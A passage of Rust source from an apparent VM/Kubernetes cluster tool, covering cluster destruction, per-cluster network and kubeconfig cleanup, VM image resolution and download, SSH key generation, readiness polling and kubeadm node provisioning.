        || ["cp", "w", "etcd"].iter().any(|role| {
            suffix
                .strip_prefix(role)
                .is_some_and(|n| !n.is_empty() && n.bytes().all(|b| b.is_ascii_digit()))
        })
}

/// Every VM this engine's own store knows about that belongs to cluster
/// `cluster_name` — empty when the cluster was not VM/SSH-provisioned at
/// all (the caller falls back to kind-mode's own resolution in that case).
pub(crate) fn cluster_vm_names(cluster_name: &str) -> Result<Vec<String>> {
    Ok(delonix_vm::list(&state_root())?
        .into_iter()
        .filter(|vm| is_cluster_vm(&vm.name, cluster_name))
        .map(|vm| vm.name)
        .collect())
}

/// `cluster destroy <name>` for a VM/SSH-provisioned cluster — the half that
/// never existed (KaaS capability audit, gap #10): `ClusterCmd::Destroy`
/// went straight to kind-mode's own `destroy`, which only ever looks at
/// containers carrying the `io.x-k8s.kind.cluster` label, so a cluster made
/// of VMs had no destroy verb at all. An operator's only way to tear one
/// down was `vm rm` on every node by hand, plus editing `~/.kube/config`
/// themselves — exactly what this same audit's own live-validation test
/// (`docs/discovery/naas-kaas-caas-auditoria-2026-10-08.md` §4.6) had to do,
/// which is how this gap went from "known" to "fixed".
///
/// Name of the network a VM cluster gets when `--network` is omitted.
///
/// DETERMINISTIC from the cluster name, and that is the whole design: it is
/// what lets [`destroy_vm_cluster`] recompute the name and recognize its own
/// network without persisting a "the engine owns this one" flag anywhere. A
/// random suffix would need that flag, and a flag that goes missing leaks a
/// network per create/destroy cycle.
///
/// The suffix also keeps the name out of the way of an operator's own: a bare
/// `lab` could collide with a network someone already has, and silently
/// attaching a cluster to it would be worse than a clumsy name. Kind mode
/// solves the same problem with a `dlx-` PREFIX (`cluster_net`); this path
/// uses a suffix instead, so a cluster's network sorts next to its own name.
fn cluster_vm_net(name: &str) -> String {
    let h = vmimage::hex_sha256(name.as_bytes());
    format!("{name}-{}", &h[..8])
}

/// Makes sure the cluster's OWN network exists, and returns its name.
///
/// Idempotent, because [`cluster_vm_net`] is deterministic: a second
/// `cluster kubeadm` for the same name finds the network already there and
/// reuses it instead of failing on a conflict.
///
/// Goes through [`super::network::create_network`] — the same entry point kind
/// mode uses — and NOT `infra::network_create` alone, which would leave the
/// `NetworkStore` without a record (see that function's own doc-comment for
/// what breaks then). The subnet is left to the allocator, told to keep off
/// the cluster's pod and service CIDRs — a node network on its own pod range
/// is routed to the pods inside every node.
fn ensure_cluster_network(cluster: &str, pod_subnet: &str, service_subnet: &str) -> Result<String> {
    let net = cluster_vm_net(cluster);
    let store = delonix_sdn::NetworkStore::open(state_root())?;
    let ranges = [
        ("pod subnet", pod_subnet),
        ("service subnet", service_subnet),
    ];
    if !super::network::ensure_cluster_node_network(&store, &net, &ranges)? {
        return Ok(net);
    }
    output::info(&super::po::tf(
        "created network \"{net}\" for cluster \"{cluster}\" (removed again by `cluster destroy`)",
        &[("net", &net), ("cluster", cluster)],
    ));
    Ok(net)
}

/// Whether a network named exactly [`cluster_vm_net`] exists — i.e. whether
/// this cluster has one of ITS OWN to remove. Asked before the confirmation
/// prompt so the prompt can say which case the operator is in.
fn owns_cluster_network(name: &str) -> bool {
    delonix_sdn::NetworkStore::open(state_root())
        .map(|s| s.get(&cluster_vm_net(name)).is_ok())
        .unwrap_or(false)
}

/// Removes the cluster's own network — and ONLY its own.
///
/// The test is the name: [`cluster_vm_net`] is deterministic, so a network
/// called exactly that is one [`ensure_cluster_network`] created. A network
/// the operator passed in `--network` has any other name and is left alone,
/// because they created it and this command did not.
///
/// Both stores, in the order kind mode's own prune uses: the declarative
/// record first, then the physical plane. Best-effort throughout — a cluster
/// whose VMs are gone must not stay undeletable because a bridge refused to.
fn remove_cluster_network(name: &str) {
    if !owns_cluster_network(name) {
        return;
    }
    let net = cluster_vm_net(name);
    if let Ok(store) = delonix_sdn::NetworkStore::open(state_root()) {
        let _ = store.remove(&net);
        delonix_sdn::infra::network_remove(&net);
    }
}

/// Removes the network only when this command CREATED it — see
/// [`remove_cluster_network`]. A network named in `--network` belongs to the
/// operator and is never touched, the same way kind-mode's own `delete` only
/// removes the network IT created (`cluster_net(name)`) and never a user's.
fn destroy_vm_cluster(name: &str, vms: &[String], force: bool) -> Result<()> {
    if !super::prune::confirm(
        force,
        &super::po::tf(
            "`cluster destroy` removes VM-provisioned cluster '{name}' — pass --force to \
             confirm when not on a terminal",
            &[("name", name)],
        ),
        Some(super::po::tf(
            "This will remove {n} VM(s) of cluster '{name}', its cached kubeconfig, and the \
             matching ~/.kube/config entries.{net}",
            &[
                ("n", &vms.len().to_string()),
                ("name", name),
                // Says which of the two cases this cluster is in, instead of
                // one sentence that is wrong half the time: a network this
                // command created goes with it, a network the operator named
                // does not.
                (
                    "net",
                    &match owns_cluster_network(name) {
                        true => super::po::tf(
                            " Its own network '{net}' goes too.",
                            &[("net", &cluster_vm_net(name))],
                        ),
                        false => super::po::t(
                            " The network it used is left alone — you created it, this command \
                             did not.",
                        )
                        .to_string(),
                    },
                ),
            ],
        )),
        super::po::t("Continue? [y/N]"),
    )? {
        return Ok(());
    }
    super::output::info(&format!(
        "{} \"{name}\"",
        super::po::t("Destroying cluster")
    ));
    let base = state_root();
    let mut p = super::output::Progress::new();
    for vm_name in vms {
        p.step(
            &format!("{} '{vm_name}'", super::po::t("Removing VM")),
            "🗑️",
        );
        vm::cmd_rm(&base, vm_name, true)?;
        p.ok();
    }
    // AFTER the VMs: a bridge with interfaces still on it is one the kernel
    // may refuse to take down. Only when the network is this command's own —
    // and only then is the step even shown, so the progress does not announce
    // work it is not doing.
    if owns_cluster_network(name) {
        p.step(
            &format!(
                "{} '{}'",
                super::po::t("Removing network"),
                cluster_vm_net(name)
            ),
            "🕸️",
        );
        remove_cluster_network(name);
        p.ok();
    }
    p.step(super::po::t("Cleaning up kubeconfig and context"), "🧹");
    let _ = std::fs::remove_file(
        base.join("clusters")
            .join(format!("{name}-kubeconfig.yaml")),
    );
    let _ = std::fs::remove_dir_all(base.join("clusters").join(name));
    let local_kubeconfig =
        std::env::var_os("HOME").map(|home| PathBuf::from(home).join(".kube").join("config"));
    match local_kubeconfig.map(|dest| remove_local_kubeconfig_entries(&dest, name)) {
        None | Some(Ok(())) => p.ok(),
        Some(Err(e)) => {
            p.step("", ""); // closes the cleanup step with ✗ before the warning
            super::output::warn(&super::po::tf(
                "could not remove kubeconfig entries for '{name}': {e}",
                &[("name", name), ("e", &e.to_string())],
            ));
        }
    }
    drop(p);
    println!(
        "{}",
        super::po::tf(
            "cluster '{name}' removed ({n} VM(s))",
            &[("name", name), ("n", &vms.len().to_string())],
        )
    );
    Ok(())
}

/// Removes the `clusters[]`/`contexts[]` entries named `cluster_name` and
/// the `users[]` entry named `<cluster_name>-admin` from the kubeconfig at
/// `dest` — the exact three names `merge_into_local_kubeconfig` writes a
/// VM/SSH cluster's kubeconfig under (same `dest` parameter shape as that
/// function, for the same reason: testable without mutating `$HOME`).
/// Clears `current-context` too, if it was pointing here: left dangling, it
/// would make a bare `kubectl` fail at EVERYTHING instead of just this one
/// cluster. Mirrors kind-mode's own `remove_kubecontext` shape exactly; not
/// the same function, because the two naming conventions differ (kind-mode
/// uses ONE name for all three kinds of entry; a VM/SSH cluster's user
/// entry is `<name>-admin`).
fn remove_local_kubeconfig_entries(dest: &Path, cluster_name: &str) -> Result<()> {
    use serde_yaml::Value;
    let Ok(txt) = std::fs::read_to_string(dest) else {
        return Ok(());
    };
    if txt.trim().is_empty() {
        return Ok(());
    }
    let mut cfg: Value = serde_yaml::from_str(&txt).map_err(|e| {
        Error::Invalid(format!(
            "{} {}: {e}",
            dest.display(),
            super::po::t("is not valid YAML")
        ))
    })?;
    let user_name = format!("{cluster_name}-admin");
    let mut changed = false;
    for (key, target) in [
        ("clusters", cluster_name),
        ("contexts", cluster_name),
        ("users", user_name.as_str()),
    ] {
        if let Some(seq) = cfg.get_mut(key).and_then(|v| v.as_sequence_mut()) {
            let before = seq.len();
            seq.retain(|e| e.get("name").and_then(|n| n.as_str()) != Some(target));
            changed |= seq.len() != before;
        }
    }
    if cfg.get("current-context").and_then(|v| v.as_str()) == Some(cluster_name) {
        if let Some(m) = cfg.as_mapping_mut() {
            m.remove(Value::from("current-context"));
        }
        changed = true;
    }
    if !changed {
        return Ok(());
    }
    let out = serde_yaml::to_string(&cfg).map_err(|e| Error::Invalid(e.to_string()))?;
    let tmp = dest.with_extension("delonix.tmp");
    std::fs::write(&tmp, out)?;
    std::fs::rename(&tmp, dest)?;
    Ok(())
}

/// Removes a VM/SSH cluster's three kubeconfig entries, but ONLY when they are
/// recognizably the ones this engine wrote.
///
/// BUG FIXED HERE: `cluster destroy <name>` only reaches `destroy_vm_cluster`
/// when the cluster still HAS VMs. A `mode: ssh` cluster — remote hosts that
/// were already live, which this engine never created a machine for — has none
/// by definition, so it falls through to kind-mode's leftover collection. That
/// path removes the cached `<name>-kubeconfig.yaml` and the state directory,
/// but its own context cleanup looks for `delonix-<name>`, which matches NONE
/// of the three names a VM/SSH cluster is merged under. Destroying such a
/// cluster therefore left all three `~/.kube/config` entries behind, so
/// `kubectl config get-contexts` kept listing a cluster whose hosts were gone
/// and `current-context` could stay pointing at it.
///
/// The guard is the `users[]` entry named `<name>-admin`: a name
/// `merge_into_local_kubeconfig` invents and nothing else on the host does. It
/// is needed because the cluster and context entries are named after the
/// cluster and nothing else, so an operator may hold an unrelated, hand-written
/// context of the same name — and collecting a leftover must not delete a
/// context for a cluster this engine never created. Without the marker the
/// triple is left strictly alone, which is why `destroy_vm_cluster` keeps
/// calling the unguarded removal: there, the VMs it just removed are the proof
/// the cluster was ours.
pub(crate) fn remove_ssh_kubeconfig_entries(dest: &Path, cluster_name: &str) -> Result<()> {
    let Ok(txt) = std::fs::read_to_string(dest) else {
        return Ok(());
    };
    let Ok(cfg) = serde_yaml::from_str::<serde_yaml::Value>(&txt) else {
        // A kubeconfig this function cannot parse is one it must not rewrite.
        // The caller is collecting leftovers and has no credentials at stake
        // here; the unguarded path is where a parse error is worth reporting.
        return Ok(());
    };
    let marker = format!("{cluster_name}-admin");
    let ours = cfg
        .get("users")
        .and_then(|v| v.as_sequence())
        .is_some_and(|seq| {
            seq.iter()
                .any(|e| e.get("name").and_then(|n| n.as_str()) == Some(marker.as_str()))
        });
    if !ours {
        return Ok(());
    }
    remove_local_kubeconfig_entries(dest, cluster_name)
}

/// The OCI reference to `vm pull` for a resolved `image_tag` that has no
/// local qcow2: if `image_tag` already looks like a full reference (has a
/// `/`, e.g. a non-official registry/repo), used as-is; otherwise it is a
/// bare tag or the `delonix-vm-k8s:<v>` local-name convention (from
/// `--k8s-version`) — either way, resolved against the OFFICIAL golden image
/// repo (`vmimage::OFFICIAL_VM_IMAGE`'s repo, same default `vm pull` uses),
/// taking only the tag portion so we never double up a `repo:` prefix.
fn official_pull_source(image_tag: &str) -> String {
    if image_tag.contains('/') {
        return image_tag.to_string();
    }
    let official_repo = vmimage::OFFICIAL_VM_IMAGE
        .rsplit_once(':')
        .map(|(repo, _tag)| repo)
        .unwrap_or(vmimage::OFFICIAL_VM_IMAGE);
    let tag = image_tag.rsplit(':').next().unwrap_or(image_tag);
    format!("{official_repo}:{tag}")
}

/// Random Angolan-style name for a NEW kubeadm cluster with no `--name` —
/// same pattern as auto-named containers and `cluster create` (kind mode,
/// `kindmode::random_cluster_name`). A kubeadm cluster has no registry entry
/// of its own — it IS its VMs (`<name>-cp1`/`<name>-w1`, see `vm_names`) — so
/// a candidate collides if any EXISTING VM name already starts with
/// `<candidate>-`.
fn random_kubeadm_cluster_name(base: &std::path::Path) -> Result<String> {
    let existing = delonix_vm::list(base)?;
    super::names::random_name(|n| {
        let prefix = format!("{n}-");
        existing.iter().any(|vm| vm.name.starts_with(&prefix))
    })
    .ok_or_else(|| {
        Error::Invalid(super::po::t("could not invent a free name — pass `--name`").into())
    })
}

/// Resolves the tag of the golden VM image to use, in order: the explicit
/// `--vm-image` (if it isn't a local image's exact name, but the
/// `delonix-vm-k8s:<v>` convention IS — e.g. `--vm-image 1.34` where `vm
/// pull` actually saved it as `delonix-vm-k8s:1.34` — the convention wins,
/// so an already-pulled image is never treated as missing over a naming
/// mismatch); else, if `--k8s-version <v>` was given, the same convention
/// name if present locally; else the only local image that exists (clear
/// error if there are 0 or more than 1 — never picks blindly among
/// several). A name (explicit or `--k8s-version`) that matches NEITHER form
/// locally is still returned as given — `provision_and_apply` pulls it from
/// the official registry (see `official_pull_source`) rather than failing
/// outright, since the golden image is a published OCI artifact precisely
/// so it does not need to be pre-pulled by hand.
///
/// The `--k8s-version`/convention matching is name-based, not a metadata
/// scan: a `vm pull`ed image has `k8s_version: null` in its own record (the
/// OCI artifact only carries the qcow2 blob, not the build metadata — a
/// known gap, see AGENTS.md), so matching by the image's OWN naming
/// convention is the one reliable signal for the common case of several k8s
/// versions pulled side by side.
pub(crate) fn resolve_vm_image(
    store: &VmImageStore,
    explicit: Option<String>,
    k8s_version: Option<&str>,
) -> Result<String> {
    if let Some(tag) = explicit {
        let images = store.list()?;
        if !images.iter().any(|img| img.name == tag) {
            let wanted = format!("delonix-vm-k8s:{tag}");
            if images.iter().any(|img| img.name == wanted) {
                return Ok(wanted);
            }
        }
        return Ok(tag);
    }
    let mut images = store.list()?;
    if let Some(v) = k8s_version {
        let wanted = format!("delonix-vm-k8s:{v}");
        if images.iter().any(|img| img.name == wanted) {
            return Ok(wanted);
        }
    }
    match images.len() {
        0 => Err(Error::Invalid(
            super::po::t("no local VM images — run `delonix vm image build` (or `pull`) first, or pass the image/disk explicitly")
                .into(),
        )),
        1 => Ok(images.remove(0).name),
        n => Err(Error::Invalid(super::po::tf(
            "{n} local VM images — say which one: `--vm-image <tag>` (cluster) or `--disk <path>` (vm create), or `--k8s-version <v>` if `delonix-vm-k8s:<v>` is one of them. Available: {names}",
            &[
                ("n", &n.to_string()),
                (
                    "names",
                    // NAMING them, instead of sending the reader to another
                    // command: the answer to "which one" is three words long and
                    // was one command away for no reason.
                    &images
                        .iter()
                        .map(|i| i.name.clone())
                        .collect::<Vec<_>>()
                        .join(", "),
                ),
            ],
        ))),
    }
}

/// Resolves the VM image to use, DOWNLOADING the official one when nothing is
/// local.
///
/// Shared by `cluster kubeadm` and `vm create` on purpose. The pull already
/// existed on the cluster path only, so the same missing image was a helpful
/// download in one command and a dead end in the other — `vm create` answered
/// "no local VM images — run `delonix vm image build` (or `pull`) first",
/// which is a research task for something the project publishes as an OCI
/// artifact precisely so it never has to be built by hand.
///
/// When the download is not possible either, the error LISTS what the official
/// repository actually offers rather than naming a command to run to find out.
pub(crate) fn resolve_or_pull_vm_image(
    store: &VmImageStore,
    explicit: Option<String>,
    k8s_version: Option<&str>,
) -> Result<String> {
    match resolve_vm_image(store, explicit.clone(), k8s_version) {
        Ok(tag) if store.qcow2_path(&tag).exists() => Ok(tag),
        // Resolved to a name whose qcow2 is absent (a `pull` that recorded
        // metadata and lost the blob, or a hand-edited store): fall through to
        // the download, which is what the caller wanted anyway.
        Ok(tag) => pull_official(store, &tag).map(|()| tag),
        Err(e) => {
            // Only the "nothing local" case is ours to fix. "Several local
            // images" is a question only the caller can answer, and downloading
            // a third would make it worse.
            if store.list().map(|l| !l.is_empty()).unwrap_or(true) {
                return Err(e);
            }
            let tag = explicit
                .or_else(|| k8s_version.map(|v| format!("delonix-vm-k8s:{v}")))
                .unwrap_or_else(|| {
                    vmimage::OFFICIAL_VM_IMAGE
                        .rsplit('/')
                        .next()
                        .unwrap_or(vmimage::OFFICIAL_VM_IMAGE)
                        .to_string()
                });
            pull_official(store, &tag).map(|()| tag)
        }
    }
}

/// Downloads `tag` from the official repository, or explains what IS there.
fn pull_official(store: &VmImageStore, tag: &str) -> Result<()> {
    vmimage::refuse_official_image_of_another_arch(std::env::consts::ARCH)?;
    let source = official_pull_source(tag);
    println!(
        "{}",
        super::po::tf(
            "VM image '{tag}' is not local — downloading from '{source}'...",
            &[("tag", tag), ("source", &source)],
        )
    );
    // `None`: no signature check on the AUTOMATIC pull. ADR-0017's Context
    // names this very path as the reason signing matters ("`delonix cluster
    // kubeadm` pulls it automatically"), and its Consequences still make
    // verification OPT-IN — "making it mandatory would break every operator who
    // builds and pushes themselves, and that is a separate decision". So the
    // widest-blast-radius path stays unverified ON PURPOSE, by that decision,
    // not by oversight. Changing it needs the ADR amended first.
    match vmimage::cmd_pull(store, &source, Some(tag.to_string()), None) {
        Ok(()) => Ok(()),
        Err(e) => {
            let repo = source.rsplit_once(':').map(|(r, _)| r).unwrap_or(&source);
            let choices = delonix_oci::registry::list_remote_tags(&state_root(), repo)
                .map(|t| t.join(", "))
                .unwrap_or_default();
            if choices.is_empty() {
                return Err(e);
            }
            Err(Error::Invalid(super::po::tf(
                "could not download '{source}': {e}. Published there: {choices} — pick one with \
                 `delonix vm image pull {repo}:<tag>`, or build your own with `delonix vm image build`.",
                &[
                    ("source", &source),
                    ("e", &e.to_string()),
                    ("choices", &choices),
                    ("repo", repo),
                ],
            )))
        }
    }
}

/// Private SSH key to use: the explicit one, or generates a new ed25519 pair in
/// `<root>/clusters/<name>/id_ed25519` (non-interactive `ssh-keygen`, no
/// passphrase — automation, same spirit as the `BatchMode=yes` already used in
/// `remote.rs`). Returns `(private_path, public_text)`.
pub(crate) fn generate_or_load_ssh_key(
    name: &str,
    explicit: Option<PathBuf>,
) -> Result<(PathBuf, String)> {
    if let Some(key) = explicit {
        let pub_path = key.with_extension("pub");
        let public = std::fs::read_to_string(&pub_path).map_err(|e| {
            Error::Invalid(format!(
                "{}: {e}",
                super::po::tf(
                    "could not read public key '{path}'",
                    &[("path", &pub_path.display().to_string())],
                )
            ))
        })?;
        return Ok((key, public.trim().to_string()));
    }
    let dir = state_root().join("clusters").join(name);
    std::fs::create_dir_all(&dir)?;
    let key_path = dir.join("id_ed25519");
    if !key_path.exists() {
        let status = Command::new("ssh-keygen")
            .args(["-q", "-t", "ed25519", "-N", "", "-f"])
            .arg(&key_path)
            .args(["-C", &format!("delonix-cluster-{name}")])
            .status()
            .map_err(|e| Error::Invalid(format!("{}: {e}", super::po::t("running ssh-keygen"))))?;
        if !status.success() {
            return Err(Error::Invalid(super::po::t("ssh-keygen failed").into()));
        }
    }
    let public = std::fs::read_to_string(key_path.with_extension("pub"))?;
    Ok((key_path, public.trim().to_string()))
}

/// Waits for a VM to become reachable over SSH: first the IP (reconciled by the
/// backend — DHCP/`domifaddr`, typically fast), then a real `ssh_check`
/// (the OS boot / sshd startup takes longer). Returns the IP.
fn wait_for_vm_ssh_ready(vm_name: &str, ssh: &SshSpec, timeout: Duration) -> Result<String> {
    let base = state_root();
    let deadline = Instant::now() + timeout;

    let ip = loop {
        let vm = delonix_vm::status(&base, vm_name)?;
        if let Some(ip) = vm.ip {
            break ip;
        }
        if Instant::now() >= deadline {
            return Err(Error::Invalid(super::po::tf(
                "VM '{vm_name}': no IP assigned within --boot-timeout",
                &[("vm_name", vm_name)],
            )));
        }
        std::thread::sleep(Duration::from_secs(3));
    };

    // BUG FIXED HERE, found live: a VM we just created can land on an IP a
    // PREVIOUS VM (recreated after a failed/removed attempt at the same name —
    // exactly what troubleshooting a stuck boot leads to) already used. libvirt's
    // NAT DHCP reservation is by MAC, so the IP is deterministic per VM name —
    // a stale entry in the invoking user's REAL `~/.ssh/known_hosts`, left over
    // from that earlier incarnation's DIFFERENT host key, then makes `ssh`
    // (`StrictHostKeyChecking=accept-new`, correctly refusing a CHANGED key —
    // this is not a bug in that check) fail every single attempt until the
    // `--boot-timeout` deadline, surfacing as a confusing "SSH did not
    // respond" that looks exactly like a slow boot but never was one. Since we
    // created this VM ourselves moments ago, any existing record for its IP is
    // known-stale garbage — safe to discard before the very first attempt
    // rather than let the user hit this blind.
    purge_known_host(&ip);

    let mut ip = ip;
    loop {
        let target = SshTarget {
            host: ip.clone(),
            user: ssh.user.clone(),
            key: ssh.key.clone(),
            port: ssh.port,
        };
        if remote::ssh_check(&target, "true") {
            return Ok(ip);
        }
        if Instant::now() >= deadline {
            return Err(Error::Invalid(super::po::tf(
                "VM '{vm_name}' (ip={ip}): SSH did not respond within --boot-timeout — the boot may still be in progress",
                &[("vm_name", vm_name), ("ip", &ip)],
            )));
        }
        std::thread::sleep(Duration::from_secs(5));
        // BUG FIXED HERE, found live: a VM's FIRST DHCP lease can be replaced by a
        // DIFFERENT one moments later (the client's initial request times out/gets
        // NAK'd and it retries — observed live: `lab-w2` was first seen at .176,
        // then silently moved to .52 mid-boot). Locking onto the first-seen IP for
        // the rest of the wait made this loop hammer a now-dead address for the
        // full `--boot-timeout` while the VM was already answering SSH elsewhere.
        // Re-poll `status()` each tick and follow the IP if it changed.
        if let Ok(vm) = delonix_vm::status(&base, vm_name) {
            if let Some(new_ip) = vm.ip {
                if new_ip != ip {
                    println!(
                        "cluster: {}",
                        super::po::tf(
                            "VM '{vm}' IP changed {old} -> {new}, retrying there",
                            &[("vm", vm_name), ("old", &ip), ("new", &new_ip)]
                        )
                    );
                    purge_known_host(&new_ip);
                    ip = new_ip;
                }
            }
        }
    }
}

/// Discards any existing `known_hosts` entry for `ip` — best-effort, see the
/// callers for why a stale entry there is expected and safe to drop.
fn purge_known_host(ip: &str) {
    let _ = std::process::Command::new("ssh-keygen")
        .args(["-R", ip])
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .status();
}

/// Where the VMs of a cluster can live. See [`node_backend`].
#[derive(Debug, PartialEq, Eq)]
enum NodeBackend {
    /// Whatever `vm create` picks is reachable from this host.
    AsChosen,
    /// Auto-detection picked one that is not, and libvirt is here to serve.
    Libvirt,
    /// Nothing usable: the nodes would never answer.
    Unreachable,
}

/// Every step of `cluster kubeadm` after the VMs exist is `ssh`/`scp` from this
/// host, and so is `kubectl` for whoever asked for the cluster. A Cloud
/// Hypervisor VM is on the engine's own rootless network, with no route from
/// here, and a libvirt one without the system connection has no address at all.
/// PURE.
///
/// `picked` is the backend a plain `vm create` would use, `asked` whether the
/// operator named it (`vm default-backend`, `DELONIX_VM_BACKEND`): a choice
/// somebody made is refused, never replaced.
fn node_backend(picked: &str, asked: bool, libvirt_system: bool) -> NodeBackend {
    match picked {
        "libvirt" if libvirt_system => NodeBackend::AsChosen,
        "cloud-hypervisor" if libvirt_system && !asked => NodeBackend::Libvirt,
        "libvirt" | "cloud-hypervisor" => NodeBackend::Unreachable,
        _ => NodeBackend::AsChosen,
    }
}

/// [`node_backend`] asked of this host, before any VM exists. It used to be
/// found out by waiting `--boot-timeout` for an SSH that could not come, with a
/// message that blamed the boot (#1783).
fn resolve_node_backend() -> Result<Option<&'static str>> {
    let standing = delonix_vm::standing_backend_choice(&state_root())?;
    let picked = delonix_vm::select_backend(standing.as_deref())?;
    let libvirt_system = delonix_vm::system_libvirt_usable()
        && delonix_vm::select_backend(Some("libvirt")).is_ok_and(|b| b.available());
    match node_backend(picked.id(), standing.is_some(), libvirt_system) {
        NodeBackend::AsChosen => Ok(None),
        NodeBackend::Libvirt => {
            output::info(super::po::t(
                "using libvirt for the nodes: a Cloud Hypervisor VM is on the engine's own \
                 network, which this host cannot reach over SSH",
            ));
            Ok(Some("libvirt"))
        }
        NodeBackend::Unreachable => Err(Error::Invalid(super::po::tf(
            "the VMs of a cluster have to be reachable from this host over SSH, and with \
             '{backend}' they would not be. Install libvirt, give your user its system connection \
             (the `libvirt` group; `virsh -c qemu:///system uri` must answer), and run `delonix \
             vm default-backend --set libvirt` if another one is set. Nothing was created",
            &[("backend", picked.id())],
        ))),
    }
}

fn provision_and_apply(args: ProvisionArgs) -> Result<()> {
    if args.control_plane == 0 {
        return Err(Error::Invalid(
            super::po::t("--control-plane must be >= 1").into(),
        ));
    }
    // Before the image is resolved (a pull), the SSH key is generated and the
    // first VM is created: the spec this function builds reaches `validate()`
    // only after all of that, and a refusal there would leave the VMs behind.
    // The etcd and load-balancer VMs are not Kubernetes nodes.
    // The WHOLE network question, not just the CNI name: the dataplane, the
    // kube-proxy mode, the MTU against the encapsulation, the CIDR
    // arithmetic, the support level. `cluster kubeadm` is the path where this
    // matters most — it is the one that creates machines, so a refusal that
    // arrived after `validate()` would arrive after the VMs existed.
    let plan = super::net_profiles::validate(&network_request_parts(
        &args.cni,
        &args.net_block,
        &args.pod_subnet,
        &args.service_subnet,
        "vm",
        args.control_plane.saturating_add(args.workers),
    ))?;
    check_env_overlap(&plan)?;
    // And, for a profile, that the artefact can actually be obtained — BEFORE
    // the VMs exist. Discovering an unreachable publisher (or an empty
    // offline cache) after five machines were created is the failure that
    // leaves the operator with the cleanup.
    if let Some(a) = plan.profile.artefact() {
        net_profiles_install::fetch_artefact(&a, plan.offline)?;
    }
    let base = state_root();
    let vm_store = VmImageStore::open(&base)?;
    // The whole "resolve, and download the official one if nothing is local"
    // now lives in ONE place, shared with `vm create`. It used to be inlined
    // here only, so the SAME missing image was a helpful download from
    // `cluster kubeadm` and a dead end from `vm create` — and when this copy
    // gained a better error, the other did not.
    // A backend that owns its storage names the node's own template
    // (`template:9000`) — there is no local qcow2 to resolve, nothing to pull,
    // and `qcow2_path` would turn a perfectly good reference into a path on
    // this host that the node cannot open. The reference travels VERBATIM, the
    // same rule `create_with` already follows for `cfg.disk`.
    //
    // The backend is not a flag of this command: it comes from the standing
    // choice (`DELONIX_VM_BACKEND` or `vm default-backend`), which is exactly
    // how a control plane provisioning onto Proxmox steers it.
    let standing = delonix_vm::standing_backend_choice(&state_root())?;
    let remote_storage = delonix_vm::backend_manages_own_storage(standing.as_deref());
    let (image_tag, disk) = if remote_storage {
        let ref_ = args.vm_image.clone().ok_or_else(|| {
            Error::Invalid(super::po::t(
                "--vm-image is required with a remote VM backend: the node's own template is the \
                 image, and there is no local store to pick one from (e.g. `template:9000`)",
            ).into())
        })?;
        (ref_.clone(), std::path::PathBuf::from(ref_))
    } else {
        let tag = resolve_or_pull_vm_image(
            &vm_store,
            args.vm_image.clone(),
            args.k8s_version.as_deref(),
        )?;
        let disk = vm_store.qcow2_path(&tag);
        (tag, disk)
    };

    output::info(&super::po::tf(
        "Creating cluster \"{name}\" (kubeadm, {image})...",
        &[("name", &args.name), ("image", &image_tag)],
    ));
    let mut p = output::Progress::new();

    // `cluster prune` must not take the directory, and the key in it, before the
    // first VM exists (#1769).
    let _in_progress = super::kindmode::CreateInProgress::mark(&args.name)?;
    let (ssh_key_path, ssh_public) = generate_or_load_ssh_key(&args.name, args.ssh_key.clone())?;
    let ssh = SshSpec {
        user: "delonix".to_string(),
        key: Some(ssh_key_path),
        port: None,
    };
    let timeout = Duration::from_secs(args.boot_timeout);

    let cp_names = vm_names(&args.name, "cp", args.control_plane);
    let worker_names = vm_names(&args.name, "w", args.workers);

    // One step per BATCH (not per VM) — same convention as `kindmode`'s own
    // `Progress` usage ("like kind/spinnies"): the spinner communicates
    // "working", the per-VM detail that used to scroll by is gone on
    // purpose. On failure, `Progress::drop` auto-closes the open step with
    // `✗` before the error propagates via `?`.
    p.step(
        &super::po::tf(
            "Provisioning {n} control-plane(s)",
            &[("n", &cp_names.len().to_string())],
        ),
        "📦",
    );
    let mut control_plane = Vec::with_capacity(cp_names.len());
    for vm_name in &cp_names {
        let ip = create_and_wait(vm_name, &disk, &args, &ssh_public, &ssh, timeout)?;
        control_plane.push(HostSpec {
            ip,
            hostname: Some(vm_name.clone()),
        });
    }
    p.ok();

    let mut worker_hosts = Vec::with_capacity(worker_names.len());
    if !worker_names.is_empty() {
        p.step(
            &super::po::tf(
                "Provisioning {n} worker(s)",
                &[("n", &worker_names.len().to_string())],
            ),
            "📦",
        );
        for vm_name in &worker_names {
            let ip = create_and_wait(vm_name, &disk, &args, &ssh_public, &ssh, timeout)?;
            worker_hosts.push(HostSpec {
                ip,
                hostname: Some(vm_name.clone()),
            });
        }
        p.ok();
    }

    let control_plane_endpoint = if control_plane.len() == 1 {
        None
    } else {
        // kubeadm HA needs a stable endpoint in front of >1 control-plane —
        // provision one extra VM (`<name>-lb`) running HAProxy as a TCP
        // passthrough LB on 6443, reusing the exact same provisioning helper
        // as every other VM in this cluster (same golden image/cloud-init).
        p.step(super::po::t("Provisioning the HAProxy load balancer"), "⚖️");
        let lb_name = format!("{}-lb", args.name);
        let lb_ip = create_and_wait(&lb_name, &disk, &args, &ssh_public, &ssh, timeout)?;
        let lb_target = SshTarget {
            host: lb_ip.clone(),
            user: ssh.user.clone(),
            key: ssh.key.clone(),
            port: ssh.port,
        };
        let backend_ips: Vec<String> = control_plane.iter().map(|h| h.ip.clone()).collect();
        lb::ensure_haproxy(&lb_target, &backend_ips)?;
        p.ok();
        Some(lb_ip)
    };

    // `--etcd-cluster <N>` — auto-provision N more VMs as a dedicated etcd
    // cluster, mirroring the conditional-LB-VM block above shape-for-shape
    // (same `create_and_wait` helper, already role-agnostic).
    let etcd_names = vm_names(&args.name, "etcd", args.etcd_cluster.unwrap_or(0));
    let mut etcd_hosts = Vec::with_capacity(etcd_names.len());
    if !etcd_names.is_empty() {
        p.step(
            &super::po::tf(
                "Provisioning {n} etcd node(s)",
                &[("n", &etcd_names.len().to_string())],
            ),
            "🗄️",
        );
        for vm_name in &etcd_names {
            let ip = create_and_wait(vm_name, &disk, &args, &ssh_public, &ssh, timeout)?;
            etcd_hosts.push(HostSpec {
                ip,
                hostname: Some(vm_name.clone()),
            });
        }
        p.ok();
    }

    // Every machine this cluster will touch has to own its address. See
    // `check_distinct_node_addresses` for the shared-DHCP-client-id incident
    // this catches and why it is refused HERE — the moment every address is
    // known and before any host is prepared. The load balancer and the etcd
    // nodes are included because they are configured over SSH exactly like the
    // control-planes and workers, so a collision on them breaks the bootstrap
    // just as thoroughly.
    let lb_label = format!("{}-lb", args.name);
    let mut provisioned: Vec<(&str, &str)> = control_plane
        .iter()
        .chain(worker_hosts.iter())
